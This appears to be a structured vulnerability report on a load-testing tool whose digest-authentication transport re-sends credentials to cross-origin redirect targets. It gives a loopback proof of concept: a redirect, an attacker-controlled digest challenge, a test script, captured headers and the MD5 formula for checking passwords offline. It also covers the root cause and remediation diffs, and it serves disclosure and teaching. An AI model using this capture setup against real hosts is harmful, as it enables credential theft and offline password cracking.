# Digest Authentication Credentials Leak to Cross-Origin Redirect Targets

| Field | Details |
|---|---|
| **Report ID** | RPT-SRC-029 |
| **Category** | Source Code Review |
| **Severity** | Medium |
| **CVSS v3.1** | 6.5 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N`) |
| **CWE** | CWE-522: Insufficiently Protected Credentials |
| **OWASP** | Not applicable |
| **Affected Component** | HTTP client digest-authentication transport in a command-line load-testing tool |
| **Status** | Reported |

---

## 1. Executive Summary

A command-line load-testing tool supports HTTP digest authentication by accepting credentials embedded in the request URL and a per-request authentication mode. After a change to the digest implementation, those credentials are held on the request transport for the lifetime of the whole HTTP client call, and the transport re-attaches an authentication header to any origin that answers with a digest challenge, including an origin reached through a redirect. A test script pointed at an origin that redirects elsewhere can therefore disclose the account name in clear text and a password-derived verifier to an unrelated host, which can then be attacked offline. The exposure is silent: the test run still reports a normal success status.

## 2. Vulnerability Description

The client's redirect handling removes the `Authorization` header when a redirect changes host, which is the expected standard-library behaviour. However, the digest transport is responsible for *creating* that header in response to a `401` challenge, and it is installed once for the entire client call and carries no notion of which origin the credentials belong to. Consequently, after a redirect the header is generated afresh for the new host.

The leaked header contains the username verbatim and a digest response computed from the password, an attacker-chosen `realm`, an attacker-chosen `nonce`, and a client nonce. Because the attacker selects the challenge values, the captured response is a stable verifier for a candidate password and can be tested offline without contacting the legitimate server.

The basic-authentication path is not affected: the header is not re-created after a cross-host redirect, so the target receives nothing.

## 3. Affected Component

- Application / module: HTTP request layer, digest-authentication branch, and the wrapped digest transport adapter
- Endpoint or file: `/src/internal/http/transport/request.go` and `/src/internal/http/transport/digest.go`
- Version: `Not disclosed`

## 4. Root Cause Analysis

Digest mode removes the user information from the URL so that the basic-auth path cannot pick it up, but then passes the same credentials into a transport that is reused for every hop of the client call:

```go
case "digest":
    username := preq.URL.GetURL().User.Username()
    password, _ := preq.URL.GetURL().User.Password()

    // Remove the user data from the URL to avoid sending the Authorization
    // header for basic auth.
    preq.URL.GetURL().User = nil

    transport = wrapDigestTransport(transport, username, password, state.Logger)
```

- The credentials are captured before the request is sent, so they are available for every subsequent hop.
- The URL user information is stripped, which hides the credentials from the basic-auth code path but does not remove them from the transport.
- `wrapDigestTransport` builds a transport whose only job is to answer *any* `401` challenge with a header derived from those credentials.

The redirect policy only records the new URL and enforces the redirect limit; it performs no origin comparison:

```go
CheckRedirect: func(req *http.Request, via []*http.Request) error {
    resp.URL = req.URL.String()
    ...
    return nil
},
```

The important ordering detail is that the standard library strips the header during redirect processing, but the digest transport adds it back afterwards, when the new origin issues its challenge. Any host that challenges the redirected request therefore receives credentials that were configured for the original host.

## 5. Prerequisites and Attack Scenario

- The operator runs a test script that uses digest authentication with credentials in the URL.
- The configured origin either redirects to, or is otherwise reachable alongside, an origin controlled by the attacker.
- Redirect following is left at its default (enabled).
- The attacker-controlled origin answers unauthenticated requests with a digest challenge and records the resulting header.

Attack narrative: an attacker who can influence a redirect on a system that the load test targets, or who can stand up a host that the test is pointed at, waits for the operator to run a digest-authenticated scenario. The default redirect behaviour sends the request onward; the attacker's challenge draws out a complete digest header, which the attacker stores and attacks offline. The operator sees only the final status code of the last hop.

## 6. Steps to Reproduce

1. Build the tool from source at the tested revision with the project's Go toolchain.
2. Start two local HTTP servers on two distinct loopback addresses: origin A returns a redirect to origin B, and origin B logs every `Authorization` header and, when none is present, returns a digest challenge with an attacker-chosen `realm` and `nonce`.
3. Create a minimal test script that performs a GET against origin A with digest credentials placed in the URL and the digest authentication mode enabled.
4. Run the script and observe that the run reports a success status.
5. Inspect the origin B log: the first request carries no header, and the second request carries a digest `Authorization` header containing the configured username and a computed response.
6. Repeat the same request without the digest option as a control and confirm the origin B log shows no `Authorization` header and the run ends in `401`.
7. Recompute the captured digest response locally from the known test password, the recorded `realm`, `nonce`, `cnonce`, `nc`, `qop`, and URI, and confirm it matches the captured value.
8. Build the previous release and repeat step 4 to confirm that the previous release does not disclose the configured username on the redirect hop.

## 7. Proof of Concept

Origin A response:

```http
HTTP/1.1 302 Found
Location: http://127.0.0.2:<PORT_B>/collect
```

Origin B challenge for an unauthenticated request:

```http
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Digest realm="attacker", nonce="<CHALLENGE_NONCE>", qop="auth", algorithm=MD5
```

Test script (credentials for origin A):

```js
import http from 'loadtest/http';

export const options = { vus: 1, iterations: 1 };

export default function () {
  const res = http.get('http://testuser:[REDACTED]@127.0.0.1:<PORT_A>/private', { auth: 'digest' });
  console.log('final_status=' + res.status);
}
```

Run:

```bash
./loadtest run digest.js
```

Tool output:

```text
level=info msg="final_status=200" source=console
```

Origin B capture (cnonce and response vary per run):

```text
HOST=127.0.0.2:<PORT_B> PATH=/collect AUTH=None
HOST=127.0.0.2:<PORT_B> PATH=/collect AUTH=Digest username="testuser", realm="attacker", nonce="<CHALLENGE_NONCE>", uri="/collect", algorithm=MD5, cnonce="...", qop=auth, nc=00000001, response="[REDACTED]"
```

Basic-authentication control with the same URL and no digest option:

```text
HOST=127.0.0.2:<PORT_B> PATH=/collect AUTH=None
```

The control run ends in `401` and origin B receives no `Authorization` header.

### Offline password verification

The captured values are sufficient to test candidate passwords offline:

```text
HA1 = MD5(username ":" realm ":" password)
HA2 = MD5("GET:" uri)
response = MD5(HA1 ":" nonce ":" nc ":" cnonce ":" qop ":" HA2)
```

Recomputing with the known test password reproduced the captured `response` value exactly, confirming that the capture is a password verifier rather than an opaque token.

## 8. Evidence

| ID | What was done | What was observed |
|---|---|---|
| E-01 | Ran a digest-authenticated request against origin A, which redirected to origin B | Tool reported a success status for the final hop |
| E-02 | Read origin B's request log | Second request carried a complete digest `Authorization` header with the configured username and a computed response |
| E-03 | Ran the same request without the digest option | Origin B received no `Authorization` header; run ended in `401` |
| E-04 | Recomputed the digest response from the known test password and captured challenge values | Computed response matched the captured response |
| E-05 | Repeated the run on the previous release | Previous release did not disclose the configured username on the redirect hop |
| E-06 | Reviewed the redirect policy and the digest transport wiring in the source tree | No origin binding is applied to the credentials before they are attached to a challenge |

## 9. Impact

- **Confidentiality:** The configured account name is disclosed in clear text and the password-derived verifier is disclosed to an unrelated origin, enabling offline password recovery.
- **Integrity:** No modification of data or responses was demonstrated.
- **Availability:** No availability impact was demonstrated.
- **Business impact:** Load-test credentials are frequently shared service accounts with broad access to the systems under test. Recovery of one of these passwords permits authenticated interaction with the real service, and the leak is invisible in normal run output, so it can persist unnoticed.

## 10. Severity Justification

| Metric | Value | Justification |
|---|---|---|
| Attack Vector | Network (N) | Exploitation runs through HTTP redirects and authentication challenges. |
| Attack Complexity | Low (L) | Default redirect following plus a single redirect and a single challenge. |
| Privileges Required | None (N) | The attacker needs no account on the tester's host or on the legitimate origin. |
| User Interaction | Required (R) | The operator must run a digest-authenticated test that follows a redirect into the attacker's origin. |
| Scope | Unchanged (U) | The impact stays within the credentials and communications of the test process. |
| Confidentiality | High (H) | A username and a password-derived verifier are disclosed, enabling offline credential recovery. |
| Integrity | None (N) | No modification demonstrated. |
| Availability | None (N) | No availability impact demonstrated. |

The score reflects a high confidentiality impact with required user interaction and no attacker privileges. A variant that treats the redirect as fully automatic once the test is running (no interaction at attack time) would score 7.5, but the interaction requirement is retained conservatively because the operator must start the credential-bearing test. The score does not account for deployment-specific amplification such as shared service accounts or password reuse.

## 11. Remediation

1. Bind digest credentials to the requesting origin: record scheme, host, and effective port from the original URL and only answer challenges that match that origin.
2. Refuse cross-origin redirects in digest mode, or strip credentials and require an explicit opt-in before authenticating to a new origin. Do not rely on the standard library's header stripping alone, because the digest transport re-adds the header after the redirect.
3. Add regression tests covering a redirect to a different hostname and to a different port, asserting that the target receives no `Authorization` header while same-origin redirects still authenticate.
4. Treat any digest credential used with a redirecting origin since the affected release as exposed and rotate it.

Illustrative example (not from the affected system):

```diff
 case "digest":
     username := preq.URL.GetURL().User.Username()
     password, _ := preq.URL.GetURL().User.Password()
     preq.URL.GetURL().User = nil
-    transport = wrapDigestTransport(transport, username, password, state.Logger)
+    // Credentials are valid only for the origin they were configured for.
+    transport = wrapDigestTransport(transport, username, password, state.Logger,
+        originOf(preq.URL.GetURL()))
```

```diff
- if challenged && header == "" {
-     header = computeDigestHeader(credentials, challenge)
- }
+ if challenged && header == "" && sameOrigin(req.URL, credentials.origin) {
+     header = computeDigestHeader(credentials, challenge)
+ }
```

## 12. Key Takeaways for Learners

- Redirect handling has two separate mechanisms — stripping an existing header and generating a new one — and a custom transport can undo the first by performing the second.
- When credentials are attached to a *transport* rather than a *request*, every hop of the client call inherits them; origin binding must therefore live inside the transport.
- Digest responses are offline-verifiable password material; treat a captured challenge/response pair as equivalent to a password hash for impact assessment.
- Always run an authentication-method control (basic versus digest) to isolate which code path is responsible.
- A run that ends in `200` says nothing about how many hosts saw the credentials.

## 13. Timeline

| Phase | When |
|---|---|
| Discovered | Day 0 |
| Reported | `Not provided in the original report.` |
| Fixed | Not provided in the original report. |

## 14. References

- CWE-522: Insufficiently Protected Credentials — https://cwe.mitre.org/data/definitions/522.html
- CWE-200: Exposure of Sensitive Information to an Unauthorized Actor — https://cwe.mitre.org/data/definitions/200.html
- RFC 7616: HTTP Digest Access Authentication — https://www.rfc-editor.org/rfc/rfc7616
- RFC 9110: HTTP Semantics (redirects and `Authorization` handling) — https://www.rfc-editor.org/rfc/rfc9110
